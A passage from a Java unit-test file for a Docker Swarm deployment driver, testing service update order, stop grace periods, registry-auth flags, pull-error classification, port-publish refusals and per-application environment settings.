    assertTrue(cli.matching("service rm").isEmpty(), "nothing is ever recreated to REMOVE an alias");
    assertFalse(cli.matching("service update").isEmpty());
  }

  @Test
  void anApplicationThatDeclaresNoAliasIsNotEvenAskedAboutThem() {
    // The other half of the estate protection, and it is what keeps this free: nothing derives an
    // alias for any service any more, so an application that declares none in config asks the whole
    // question for no CLI call at all — the shape missingDeclaredVolume takes for the services that
    // declare no volume. It was already true of an environment service before the plane was
    // deleted; it is true of every service now, which is why this is the ordinary case and not a
    // plane's exemption.
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));

    driver.apply(spec());

    assertEquals(0, cli.count(SwarmDeploymentDriver.SPEC_NETWORK_ALIASES_FORMAT));
    assertTrue(cli.matching("service rm").isEmpty());
    assertFalse(cli.matching("service update").isEmpty());
  }

  @Test
  void anAliasInspectThatCannotAnswerRecreatesNothing() {
    // The volume arm's stance, for the same reason: this risks destroying a running service over a
    // CLI call that failed, where carrying the alias one deployment longer risks nothing at all.
    // The next deployment asks again.
    //
    // It used to stage the case with a PLATFORM spec, because the derived tier-qualified alias was
    // the only alias a fixture needed no config for. With the plane deleted there is no derived
    // alias, and a service that declares none is never asked about them at all — so the inspect
    // this test is about would never be issued and the assertions would pass saying nothing. The
    // alias is declared in config, which is what puts a real inspect on the wire to fail.
    SwarmDeploymentDriver driver =
        driver(
            Map.of(
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.aliases[0]",
                "registry.dev.localhost"));
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("TaskTemplate.Networks", result(1, "Error: No such service"));

    driver.apply(spec());

    assertTrue(cli.matching("service rm").isEmpty(), "a failed inspect is never a reason to remove");
    assertFalse(cli.matching("service update").isEmpty());
  }

  @Test
  void theDeployersOwnServiceIsNeverRemovedToGiveItAnAlias() {
    // The one member of the fleet that must never take this arm. Removing the service this process
    // answers on would leave nothing to create the successor; the alias waits for a hand that is
    // not this one.
    //
    // The deployer used to be a PLATFORM service, which is how this test used to stage itself — a
    // platform spec, the bare `qits-gateway` label, and the derived alias as the thing being
    // withheld. There is no plane and no derived alias, so the deployer is an ordinary service
    // named after its wire alias like everything else, and the alias it would be recreated for is
    // one config declares. The claim is untouched: a self-update does not even ASK, because no
    // answer could make removing itself right.
    SwarmDeploymentDriver driver =
        driver(
            Map.of(
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.aliases[0]",
                "registry.dev.localhost"));
    driver.hostnameFile = hostnameFile("task-container-id");
    cli.script("Config.Labels", result(0, "dev-qits-gateway"));
    cli.script("--format {{.ID}}", result(0, "svc123"));
    cli.script("TaskTemplate.Networks", result(0, ""));

    DeploymentDriver.ApplyResult applied = driver.apply(spec());

    assertEquals(DeploymentDriver.ApplyOutcome.HANDED_OFF, applied.outcome());
    assertTrue(cli.matching("service rm").isEmpty(), "never its own service");
    assertEquals(
        0,
        cli.count(SwarmDeploymentDriver.SPEC_NETWORK_ALIASES_FORMAT),
        "a self-update does not even ask: no answer could make removing itself right");
  }

  @Test
  void theUpdateOrderIsTheRepositorysAndStopFirstIsTheOptOut() {
    List<String> argv =
        driver()
            .buildUpdateArgv(
                spec(
                    DeploymentDriver.UpdateOrder.STOP_FIRST,
                    List.of()),
                "dev-qits-gateway");

    assertTrue(argv.containsAll(List.of("--update-order", "stop-first")), argv.toString());
    // It still rolls back — it just has a gap in service, which is what those applications have
    // today anyway.
    assertTrue(argv.containsAll(List.of("--update-failure-action", "rollback")));
    // ...and it rolls back stop-first too. An application that cannot be two processes at once
    // cannot be two on the way back either: a start-first rollback of a host-port binder would start
    // the predecessor beside the failed successor still holding the port, and deadlock.
    assertTrue(argv.containsAll(List.of("--rollback-order", "stop-first")), argv.toString());
    assertFalse(argv.contains("start-first"), "no half of the policy overlaps: " + argv);
    // The grace period is unconditional too: an opt-out from the overlap is not an opt-out from a
    // clean shutdown.
    assertTrue(argv.containsAll(List.of("--stop-grace-period", "30s")));
  }

  @Test
  void aDeclaredStopGraceReachesBothTheCreateAndTheUpdate() {
    // qits-1170: a proxy carrying a long download keeps it for as long as its repository says, on
    // the first deployment (a create) and on every one after (an update) alike — a flag only one
    // argv carried would be docker's default until the next shape change, or reset by nothing.
    DeploymentDriver.ServiceSpec patient = withGrace(spec(), Duration.ofMinutes(10));
    SwarmDeploymentDriver driver = driver();

    List<String> create = driver.buildCreateArgv(patient, "dev-qits-gateway", List.of("qits-net"));
    List<String> update = driver.buildUpdateArgv(patient, "dev-qits-gateway");

    for (List<String> argv : List.of(create, update)) {
      assertTrue(argv.containsAll(List.of("--stop-grace-period", "600s")), argv.toString());
      assertEquals(
          1, argv.stream().filter("--stop-grace-period"::equals).count(), "once: " + argv);
    }
  }

  @Test
  void aGraceIsSpelledTheWayDockerReadsIt() {
    assertEquals("30s", SwarmDeploymentDriver.goDuration(Duration.ofSeconds(30)));
    assertEquals("570s", SwarmDeploymentDriver.goDuration(Duration.ofSeconds(570)));
    assertEquals("3600s", SwarmDeploymentDriver.goDuration(Duration.ofHours(1)));
    assertEquals("1500ms", SwarmDeploymentDriver.goDuration(Duration.ofMillis(1500)));
  }

  /** The same spec, from a repository that declared a {@code stop_grace_period} of its own. */
  private static DeploymentDriver.ServiceSpec withGrace(
      DeploymentDriver.ServiceSpec spec, Duration grace) {
    return new DeploymentDriver.ServiceSpec(
        spec.environmentId(),
        spec.environmentName(),
        spec.applicationId(),
        spec.applicationName(),
        spec.deploymentId(),
        spec.commitSha(),
        spec.version(),
        spec.deploymentName(),
        spec.wireAlias(),
        spec.networks(),
        spec.imageRef(),
        spec.healthPath(),
        spec.healthCmd(),
        spec.availableOnEnv(),
        spec.updateOrder(),
        spec.publishMode(),
        spec.resources(),
        spec.volumes(),
        grace);
  }

  @Test
  void nothingCarriesARegistryCredentialUntilTheKeySaysSo() {
    // The shipped state, and it is stated rather than assumed: reads on the platform's registry are
    // anonymous today, so both argvs are what they were byte for byte.
    assertFalse(
        driver()
            .buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net"))
            .contains("--with-registry-auth"));
    assertFalse(
        driver().buildUpdateArgv(spec(), "dev-qits-gateway").contains("--with-registry-auth"));
  }

  @Test
  void theCredentialRidesBothArgvsSoTheAGENTSPullIsAuthenticatedToo() {
    // The flag serialises the CLI's credential into the service spec, which is what the swarm agent
    // pulls with. The warm-up `docker pull` is this process's own and proves nothing about the node
    // — so a create that carried it and an update that did not would authenticate the first
    // deployment of a service and refuse every one after it.
    SwarmDeploymentDriver driver = driver();
    driver.registryAuth = true;

    assertTrue(
        driver
            .buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net"))
            .contains("--with-registry-auth"));
    assertTrue(driver.buildUpdateArgv(spec(), "dev-qits-gateway").contains("--with-registry-auth"));
    // It sits beside --no-resolve-image rather than instead of it: one says do not turn the tag
    // into a digest, the other says hand the agents a credential for the pull they do later.
    assertTrue(
        driver
            .buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net"))
            .contains("--no-resolve-image"));
  }

  @Test
  void aRefusedPullIsItsOwnOutcomeInEveryWordingDockerHasForIt() {
    // Each of these is a real docker phrasing, and the first is the one that used to be read as a
    // missing image — it carries "repository does not exist" inside it, which is why the refusal
    // list is asked first.
    List<String> refusals =
        List.of(
            "Error response from daemon: pull access denied for qits/qits-gateway, repository does"
                + " not exist or may require 'docker login'",
            "denied: requested access to the resource is denied: authorization failed",
            "no basic auth credentials",
            "unauthorized: authentication required");

    for (String refusal : refusals) {
      SwarmDeploymentDriver driver = driver();
      cli.script("pull", result(1, refusal));

      DeploymentDriver.PullResult pulled = driver.pull(IMAGE);

      assertEquals(DeploymentDriver.PullOutcome.AUTH_REFUSED, pulled.outcome(), refusal);
      assertTrue(pulled.detail().contains(refusal), pulled.detail());
    }
  }

  @Test
  void anAbsentTagIsStillAMissingImage() {
    // The narrowed meaning: the registry answered and has no such thing, which indicts the
    // repository's own publishing step and nothing about a credential.
    for (String absence : List.of("manifest unknown", "Error: image not found", "name unknown")) {
      SwarmDeploymentDriver driver = driver();
      cli.script("pull", result(1, absence));

      assertEquals(
          DeploymentDriver.PullOutcome.IMAGE_MISSING, driver.pull(IMAGE).outcome(), absence);
    }
  }

  @Test
  void aFailureNeitherListRecognisesIsStillAnError() {
    // The narrowness rule, unchanged by the second list: a daemon that is down must never read as
    // "nothing published this build" and must never read as "check the credential" either.
    SwarmDeploymentDriver driver = driver();
    cli.script("pull", result(1, "Cannot connect to the Docker daemon at unix:///var/run/docker.sock"));

    assertEquals(DeploymentDriver.PullOutcome.ERROR, driver.pull(IMAGE).outcome());
  }

  @Test
  void aFailedPullReportsTheErrorLineNotTheFirstProgressLine() {
    // qits-3261: twice a deployment ended `FAILED: <version>: Pulling from qits/<app>`, which is
    // the first progress line; the daemon's error was further down.
    SwarmDeploymentDriver driver = driver();
    String error =
        "failed to register layer: failed to cleanup \"extract-123\": snapshot extract-123 does"
            + " not exist: not found";
    cli.script(
        "pull",
        result(
            1,
            "2026.1208.1: Pulling from qits/qits-ci\n"
                + "a1b2c3: Pulling fs layer\n"
                + "a1b2c3: Downloading  1.2MB/3.4MB\n"
                + "a1b2c3: Download complete\n"
                + "a1b2c3: Extracting  3.4MB/3.4MB\n"
                + error
                + "\n"));

    DeploymentDriver.PullResult pulled = driver.pull(IMAGE);

    assertEquals(DeploymentDriver.PullOutcome.ERROR, pulled.outcome());
    assertEquals(error, pulled.detail().lines().findFirst().orElseThrow(), pulled.detail());
    assertTrue(pulled.detail().contains("Pulling from qits/qits-ci"), "the output is kept below it");
  }

  @Test
  void aPullThatPrintedOnlyProgressNamesItsLastLine() {
    assertEquals(
        "b: Waiting\n--- docker pull output ---\nv: Pulling from qits/x\nb: Waiting",
        SwarmDeploymentDriver.pullError("v: Pulling from qits/x\nb: Waiting\n"));
    assertEquals("docker pull failed and printed nothing", SwarmDeploymentDriver.pullError(""));
    assertEquals("Error response from daemon: boom", SwarmDeploymentDriver.pullError("Error response from daemon: boom\n"));
  }

  @Test
  void everyExtraIsRenderedInSwarmsOwnSpelling() {
    // Nothing is translated out of a docker argv any more: config states mounts, publishes, groups
    // and environment, and this is what they are called on a service create.
    SwarmDeploymentDriver driver =
        driver(
            Map.of(
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.mounts[0]", "volume:qits-data:/data",
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.mounts[1]",
                    "bind:/var/run/docker.sock:/var/run/docker.sock",
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.mounts[2]",
                    "volume:qits-docs:/docs:ro",
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.groups[0]", "992",
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.env.FOO", "bar",
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.publishes[0]", "8081:8080",
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.publishes[1]", "5353:8053/udp"));

    List<String> argv = driver.buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net"));

    assertTrue(argv.containsAll(List.of("--mount", "type=volume,source=qits-data,target=/data")));
    assertTrue(
        argv.containsAll(
            List.of("--mount", "type=bind,source=/var/run/docker.sock,target=/var/run/docker.sock")),
        argv.toString());
    assertTrue(
        argv.containsAll(List.of("--mount", "type=volume,source=qits-docs,target=/docs,readonly")));
    assertTrue(argv.containsAll(List.of("--group", "992")));
    assertTrue(argv.containsAll(List.of("--env", "FOO=bar")));
    // mode=host rather than the ingress default: it is per node, like a plain `docker run`, and
    // this platform is one node.
    assertTrue(argv.containsAll(List.of("--publish", "published=8081,target=8080,mode=host")));
    assertTrue(
        argv.containsAll(List.of("--publish", "published=5353,target=8053,protocol=udp,mode=host")),
        argv.toString());
    assertEquals(IMAGE, argv.get(argv.size() - 1));
  }

  @Test
  void anIngressServiceHandsItsPortToTheRoutingMeshAndKeepsStartFirst() {
    // The mode is the repository's publish_mode, and it is the whole of what changes: the port is
    // held by the mesh rather than by the task, so the successor can start while the predecessor
    // is still serving — which is why the update order stays start-first beside it.
    SwarmDeploymentDriver driver =
        driver(
            Map.of(
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.publishes[0]", "8080:8080",
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.publishes[1]", "5353:8053/udp"));

    List<String> argv =
        driver.buildCreateArgv(
            spec(
                DeploymentDriver.UpdateOrder.START_FIRST,
                DeploymentDriver.PublishMode.INGRESS,
                List.of()),
            "dev-qits-gateway",
            List.of("qits-net"));

    assertTrue(
        argv.containsAll(List.of("--publish", "published=8080,target=8080,mode=ingress")),
        argv.toString());
    assertTrue(
        argv.containsAll(
            List.of("--publish", "published=5353,target=8053,protocol=udp,mode=ingress")),
        argv.toString());
    assertTrue(argv.containsAll(List.of("--update-order", "start-first")), argv.toString());
  }

  @Test
  void anIngressServiceThatDeclaresStopFirstStillGetsStopFirst() {
    // The two keys are independent statements and nothing derives one from the other: a repository
    // that has a reason to say stop-first is not overruled by its publish mode.
    List<String> argv =
        driver()
            .buildUpdateArgv(
                spec(
                    DeploymentDriver.UpdateOrder.STOP_FIRST,
                    DeploymentDriver.PublishMode.INGRESS,
                    List.of()),
                "dev-qits-gateway");

    assertTrue(argv.containsAll(List.of("--update-order", "stop-first")), argv.toString());
  }

  @Test
  void anIngressPublishStillCannotNameAnAddress() {
    // Swarm's publish has no ip field in EITHER mode, so the refusal is the mode-independent one:
    // ingress binds 0.0.0.0 exactly as host does, and the mode changes who holds the port rather
    // than who can reach it.
    SwarmDeploymentDriver driver =
        driver(
            Map.of(
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.publishes[0]",
                "127.0.0.1:9000:9000"));

    ServiceExtras.Refused refused =
        assertThrows(
            ServiceExtras.Refused.class,
            () ->
                driver.buildCreateArgv(
                    spec(
                        DeploymentDriver.UpdateOrder.START_FIRST,
                        DeploymentDriver.PublishMode.INGRESS,
                        List.of()),
                    "dev-qits-gateway",
                    List.of("qits-net")));
    assertTrue(refused.getMessage().contains("127.0.0.1"), refused.getMessage());
  }

  @Test
  void aPublishThatDemandsAnIpIsRefusedRatherThanWidened() {
    // Swarm's publish syntax has no ip field in either mode — measured: a host-mode publish listens
    // on 0.0.0.0. A port that was deliberately on loopback must not quietly become a port on every
    // interface, so the deployment is refused and says which port and which address.
    SwarmDeploymentDriver driver =
        driver(
            Map.of(
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.publishes[0]",
                "127.0.0.1:9000:9000"));

    ServiceExtras.Refused refused =
        assertThrows(
            ServiceExtras.Refused.class,
            () -> driver.buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net")));
    assertTrue(refused.getMessage().contains("127.0.0.1"), refused.getMessage());

    // Nothing was applied: the argv is built before the command runs, so the deployment is a
    // refusal with the detail on the row and a platform that did not change.
    cli.script("--format {{.ID}}", result(1, "no such service"));
    DeploymentDriver.ApplyResult applied = driver.apply(spec());
    assertEquals(DeploymentDriver.ApplyOutcome.REFUSED, applied.outcome());
    assertTrue(applied.detail().contains("9000"), applied.detail());
    assertTrue(cli.matching("service create").isEmpty(), "nothing was created");
  }

  @Test
  void everyInterfaceIsSaidOutLoudRatherThanImplied() {
    // The registry's publish is dialled by the HOST's docker daemon, so it cannot be private to the
    // overlay. 0.0.0.0 is how the generated config says that on purpose — and it is the one ip
    // swarm can honour, because it is the one it does anyway.
    SwarmDeploymentDriver driver =
        driver(
            Map.of(
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.publishes[0]", "0.0.0.0:8081:8080"));

    assertTrue(
        driver
            .buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net"))
            .containsAll(List.of("--publish", "published=8081,target=8080,mode=host")));
  }

  @Test
  void anUnreadableExtraRefusesTheDeployment() {
    // Config is typed now, so an unknown key is a bug rather than a word this driver does not
    // speak. It used to be a WARN and a dropped flag — a container that boots without its volume.
    SwarmDeploymentDriver driver =
        driver(Map.of(DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.add-hosts[0]", "a:1.2.3.4"));

    assertThrows(
        ServiceExtras.Refused.class,
        () -> driver.buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net")));
  }

  @Test
  void extrasOfAnotherApplicationDoNotLeakIn() {
    // The absence is the assertion that matters: only the deployed application's own keys reach
    // its argv, so one application's socket bind cannot ride along on a sibling's deployment —
    // including a sibling whose name merely starts with this one's.
    SwarmDeploymentDriver driver =
        driver(
            Map.of(
                DeploymentDriver.EXTRAS_PREFIX + "qits-workspaces.mounts[0]",
                    "bind:/var/run/docker.sock:/var/run/docker.sock",
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway-daemon.mounts[0]",
                    "bind:/var/run/docker.sock:/var/run/docker.sock"));

    List<String> argv = driver.buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net"));

    assertEquals(IMAGE, argv.get(argv.size() - 1));
    assertTrue(argv.stream().noneMatch(argument -> argument.contains("docker.sock")));
  }

  @Test
  void theExtrasAreAskedForThisDeploymentsOwnPlace() {
    // The read is addressed by (application, environment), and both have to be THIS spec's. The
    // argv looks identical whichever place the answer came from: a builder that passed the wrong
    // tier would produce a perfectly well-formed service carrying another environment's settings.
    // Once per argv — the pair is recorded per call.
    List<List<String>> asked = new ArrayList<>();
    SwarmDeploymentDriver driver =
        driver(
            (application, environmentName) -> {
              asked.add(List.of(application, environmentName));
              return new SmallRyeConfigBuilder().build();
            });

    driver.buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net"));
    driver.buildUpdateArgv(spec(), "dev-qits-gateway");

    assertEquals(List.of(List.of("qits-gateway", "dev"), List.of("qits-gateway", "dev")), asked);
  }

  @Test
  void aSettingChangedAfterBootReachesTheNextArgv() {
    // The 2026-08-16 failure, on both argv builders: a deployment re-stamped last boot's value over
    // a fix. The source is read per argv, so a value changed between two deployments is the value
    // the second one carries.
    PdSetting url = setting("QITS_EVENTS_URL", "http://dev-qits-events:9090", false);
    List<PdSetting> rows = new ArrayList<>(List.of(url));
    SwarmDeploymentDriver driver = settingsDriver(rows);

    assertTrue(
        driver
            .buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net"))
            .containsAll(List.of("--env", "QITS_EVENTS_URL=http://dev-qits-events:9090")));

    url.value = "http://dev-qits-events:9191";

    assertTrue(
        driver
            .buildUpdateArgv(spec(), "dev-qits-gateway")
            .containsAll(List.of("--env-add", "QITS_EVENTS_URL=http://dev-qits-events:9191")),
        "an update states the environment in full, so a changed setting reaches a live service");
  }

  @Test
  void aDeletedSettingIsRemovedFromTheLiveServiceByTheNextUpdate() {
    // The settings store is SOLE: a row deleted from pd_setting is absent from the next argv, and
    // the update's diff --env-rm's it from the live service — with no boot-config copy of the
    // extras key able to bring it back (ExtrasSnapshot's filter).
    List<PdSetting> rows =
        new ArrayList<>(
            List.of(
                setting("QITS_EVENTS_URL", "http://dev-qits-events:8080", false),
                setting("QITS_RETIRED_TOKEN", "s3cret", true)));
    SwarmDeploymentDriver driver =
        settingsDriver(
            rows,
            Map.of(
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.env.QITS_RETIRED_TOKEN",
                "stale-from-last-boot"));
    cli.script(
        SwarmDeploymentDriver.SPEC_ENV_FORMAT,
        result(0, "QITS_EVENTS_URL=http://dev-qits-events:8080\nQITS_RETIRED_TOKEN=s3cret\n"));

    List<String> before = driver.buildUpdateArgv(spec(), "dev-qits-gateway");
    assertTrue(
        before.containsAll(List.of("--env-add", "QITS_RETIRED_TOKEN=s3cret")),
        "a secret setting renders verbatim: " + before);
    assertFalse(before.contains("--env-rm"), before.toString());

    rows.removeIf(row -> row.settingKey.equals("QITS_RETIRED_TOKEN"));
    List<String> after = driver.buildUpdateArgv(spec(), "dev-qits-gateway");

    assertTrue(after.containsAll(List.of("--env-rm", "QITS_RETIRED_TOKEN")), after.toString());
    assertTrue(
        after.stream().noneMatch(argument -> argument.startsWith("QITS_RETIRED_TOKEN=")),
        "neither the deleted row nor the boot layer's stale copy is stated: " + after);
    assertTrue(
        after.containsAll(List.of("--env-add", "QITS_EVENTS_URL=http://dev-qits-events:8080")),
        after.toString());
  }

  /**
   * {@link #spec()} as a deployment whose {@code deployments.yml} declares {@code image_defaults:}
   * (qits-2009, qits-2048): every other component as it is there.
   */
  private DeploymentDriver.ServiceSpec spec(Map<String, String> imageDefaults) {
    DeploymentDriver.ServiceSpec base = spec();
    return new DeploymentDriver.ServiceSpec(
        base.environmentId(),
        base.environmentName(),
        base.applicationId(),
        base.applicationName(),
        base.deploymentId(),
        base.commitSha(),
        base.version(),
        base.deploymentName(),
        base.wireAlias(),
        base.networks(),
        base.imageRef(),
        base.healthPath(),
        base.healthCmd(),
        base.availableOnEnv(),
        base.updateOrder(),
        base.publishMode(),
        base.resources(),
        base.volumes(),
        base.stopGracePeriod(),
        base.shape(),
        base.renamedFrom(),
        base.takesOverPredecessor(),
        base.exposure(),
        base.variant(),
        imageDefaults);
  }

  @Test
  void aSettingEqualToADeclaredImageDefaultIsRemovedByTheRetiringDeploymentsOwnUpdate() {
    // qits-2048: the deployment whose image_defaults: retires a row is built from the store BEFORE
    // the row is deleted. Read unfiltered, it --env-add'ed the very variable it was retiring and
    // the live service kept it until some later deployment. Now an equal row is not stated, so the
    // update's ordinary diff --env-rm's it — the image ships the same value.
    List<PdSetting> rows =
        new ArrayList<>(
            List.of(
                setting("QITS_EVENTS_URL", "http://dev-qits-events:8080", false),
                setting("QUARKUS_TLS_RELOAD_PERIOD", "1m", false)));
    SwarmDeploymentDriver driver = settingsDriver(rows);
    cli.script(
        SwarmDeploymentDriver.SPEC_ENV_FORMAT,
        result(0, "QITS_EVENTS_URL=http://dev-qits-events:8080\nQUARKUS_TLS_RELOAD_PERIOD=1m\n"));

    List<String> argv =
        driver.buildUpdateArgv(spec(Map.of("QUARKUS_TLS_RELOAD_PERIOD", "1m")), "dev-qits-gateway");

    assertTrue(argv.containsAll(List.of("--env-rm", "QUARKUS_TLS_RELOAD_PERIOD")), argv.toString());
    assertTrue(
        argv.stream().noneMatch(argument -> argument.startsWith("QUARKUS_TLS_RELOAD_PERIOD=")),
        "the variable equal to the image default is not stated: " + argv);
    assertTrue(
        argv.containsAll(List.of("--env-add", "QITS_EVENTS_URL=http://dev-qits-events:8080")),
        "an undeclared row is stated as ever: " + argv);
  }

  @Test
  void aSettingThatOverridesADeclaredImageDefaultIsStillStated() {
    // A row holding any other value is an override: the retirement never deletes it, so the argv
    // must keep stating it — and must not remove it. Exact comparison: `staging` is not
    // `production`, and `30s` is not `1m`.
    List<PdSetting> rows =
        new ArrayList<>(
            List.of(
                setting("QITS_EDGE_ACME_MODE", "staging", false),
                setting("QUARKUS_TLS_RELOAD_PERIOD", "30s", false)));
    SwarmDeploymentDriver driver = settingsDriver(rows);
    cli.script(
        SwarmDeploymentDriver.SPEC_ENV_FORMAT,
        result(0, "QITS_EDGE_ACME_MODE=staging\nQUARKUS_TLS_RELOAD_PERIOD=30s\n"));

    List<String> argv =
        driver.buildUpdateArgv(
            spec(
                Map.of(
                    "QITS_EDGE_ACME_MODE", "production",
                    "QUARKUS_TLS_RELOAD_PERIOD", "1m")),
            "dev-qits-gateway");

    assertTrue(
        argv.containsAll(List.of("--env-add", "QITS_EDGE_ACME_MODE=staging")), argv.toString());
    assertTrue(
        argv.containsAll(List.of("--env-add", "QUARKUS_TLS_RELOAD_PERIOD=30s")), argv.toString());
    assertFalse(argv.contains("--env-rm"), "an override is never removed: " + argv);
  }

  @Test
  void aCreateDoesNotWriteASettingEqualToADeclaredImageDefault() {
    // The same reading on the create: a service created by the retiring deployment never carries
    // the variable the image ships, while an override and an undeclared row are written as ever.
    List<PdSetting> rows =
        new ArrayList<>(
            List.of(
                setting("QITS_EVENTS_URL", "http://dev-qits-events:8080", false),
                setting("QITS_EDGE_ACME_MODE", "staging", false),
                setting("QUARKUS_TLS_RELOAD_PERIOD", "1m", false)));
    SwarmDeploymentDriver driver = settingsDriver(rows);

    List<String> argv =
        driver.buildCreateArgv(
            spec(
                Map.of(
                    "QUARKUS_TLS_RELOAD_PERIOD", "1m",
                    "QITS_EDGE_ACME_MODE", "production")),
            "dev-qits-gateway",
            List.of("qits-net"));

    assertTrue(
        argv.stream().noneMatch(argument -> argument.startsWith("QUARKUS_TLS_RELOAD_PERIOD=")),
        argv.toString());
    assertTrue(argv.containsAll(List.of("--env", "QITS_EDGE_ACME_MODE=staging")), argv.toString());
    assertTrue(
        argv.containsAll(List.of("--env", "QITS_EVENTS_URL=http://dev-qits-events:8080")),
        argv.toString());
  }

  @Test
  void noImageDefaultsRendersExactlyTheArgvItAlwaysDid() {
    // A spec without image_defaults: is every deployment today, and its argv must not move a byte.
    List<PdSetting> rows =
        new ArrayList<>(List.of(setting("QUARKUS_TLS_RELOAD_PERIOD", "1m", false)));
    SwarmDeploymentDriver driver = settingsDriver(rows);

    assertEquals(
        driver.buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net")),
        driver.buildCreateArgv(spec(Map.of()), "dev-qits-gateway", List.of("qits-net")));
    assertEquals(
        driver.stagedEnvironment(spec(), true), driver.stagedEnvironment(spec(Map.of()), true));
  }

  // --- inherit_settings (qits-2784) ----------------------------------------------------------

  /** A driver whose extras are each application's own rows of {@code rows}, as the store holds them. */
  private SwarmDeploymentDriver perApplicationSettingsDriver(List<PdSetting> rows) {
    Config boot = new SmallRyeConfigBuilder().build();
    return driver(
        (application, environmentName) ->
            ExtrasSnapshot.over(
                boot,
                SettingsExtrasSource.render(
                    application,
                    rows.stream()
                        .filter(row -> row.applicationName.equals(application))
                        .filter(row -> row.environmentName.equals(environmentName))
                        .toList()),
                "pd_setting " + application));
  }

  private static PdSetting setting(String application, String key, String value) {
    PdSetting row = setting(key, value, false);
    row.applicationName = application;
    return row;
  }

  /** {@code qits-edge-private}, the variant {@code private}, reading {@code keys} from qits-edge. */
  private DeploymentDriver.ServiceSpec inheriting(List<String> keys) {
    DeploymentDriver.ServiceSpec base = variantSpec("qits-edge-private", "private");
    return new DeploymentDriver.ServiceSpec(
        base.environmentId(),
        base.environmentName(),
        base.applicationId(),
        base.applicationName(),
        base.deploymentId(),
        base.commitSha(),
        base.version(),
        base.deploymentName(),
        base.wireAlias(),
        base.networks(),
        base.imageRef(),
        base.healthPath(),
        base.healthCmd(),
        base.availableOnEnv(),
        base.updateOrder(),
        base.publishMode(),
        base.resources(),
        base.volumes(),
        base.stopGracePeriod(),
        base.shape(),
        base.renamedFrom(),
        base.takesOverPredecessor(),
        base.exposure(),
        base.variant(),
        base.imageDefaults(),
        base.routing(),
        new DeploymentDriver.InheritedSettings("qits-edge", keys));
  }

  @Test
  void aVariantGetsTheSettingsItInheritsFromItsMainApplicationAndNoOthers() {
    SwarmDeploymentDriver driver =
        perApplicationSettingsDriver(
            List.of(
                setting("qits-edge", "QITS_EDGE_DNS_NODE_ADDRESS", "46.224.171.33"),
                setting("qits-edge", "QITS_EDGE_ACME_EMAIL", "ops@example.com"),
                setting("qits-edge", "QITS_EDGE_ONLY_MINE", "main")));

    List<String> argv =
        driver.buildCreateArgv(
            inheriting(List.of("QITS_EDGE_DNS_NODE_ADDRESS", "QITS_EDGE_ACME_EMAIL")),
            "dev-qits-edge-private",
            List.of("qits-private"));

    assertTrue(
        argv.containsAll(List.of("--env", "QITS_EDGE_DNS_NODE_ADDRESS=46.224.171.33")),
        argv.toString());
    assertTrue(
        argv.containsAll(List.of("--env", "QITS_EDGE_ACME_EMAIL=ops@example.com")), argv.toString());
    assertTrue(
        argv.stream().noneMatch(argument -> argument.startsWith("QITS_EDGE_ONLY_MINE=")),
        "a setting the variant does not name stays the main application's: " + argv);
    assertTrue(
        driver
            .stagedEnvironment(inheriting(List.of("QITS_EDGE_ACME_EMAIL")), true)
            .contains("QITS_EDGE_ACME_EMAIL=ops@example.com"),
        "the settings preview reads the same build");
  }

  @Test
  void aVariantInheritingASettingItsMainApplicationDoesNotHoldIsRefused() {
    SwarmDeploymentDriver driver =
        perApplicationSettingsDriver(
            List.of(setting("qits-edge", "QITS_EDGE_DNS_NODE_ADDRESS", "46.224.171.33")));
    cli.script("--format {{.ID}}", result(1, "no such service"));

    DeploymentDriver.ApplyResult applied =
        driver.apply(inheriting(List.of("QITS_EDGE_DNS_NODE_ADDRESS", "QITS_EDGE_ACME_EMAIL")));

    assertEquals(DeploymentDriver.ApplyOutcome.REFUSED, applied.outcome());
    assertTrue(
        applied.detail().contains("inherit_settings names QITS_EDGE_ACME_EMAIL, which qits-edge holds"
            + " no setting for in dev"),
        applied.detail());
    assertTrue(cli.matching("service create").isEmpty(), "nothing was created");
  }

  @Test
  void aMainDeploymentInheritsNothingAndRendersWhatItAlwaysDid() {
    SwarmDeploymentDriver driver =
        perApplicationSettingsDriver(
            List.of(
                setting("qits-gateway", "QITS_EVENTS_URL", "http://dev-qits-events:8080"),
                setting("qits-edge", "QITS_EDGE_ACME_EMAIL", "ops@example.com")));
    List<String> argv = driver.buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net"));
    assertTrue(argv.stream().noneMatch(argument -> argument.startsWith("QITS_EDGE_ACME_EMAIL=")));
    assertTrue(
        argv.containsAll(List.of("--env", "QITS_EVENTS_URL=http://dev-qits-events:8080")),
        argv.toString());
  }

  @Test
  void anExtrasSourceThatCannotAnswerIsARefusedDeploymentRatherThanTheBootValues() {
    // A fall-back would ship stale values invisibly: a green deployment carrying whatever the
    // process booted with. The refusal names what could not be read, and nothing is created.
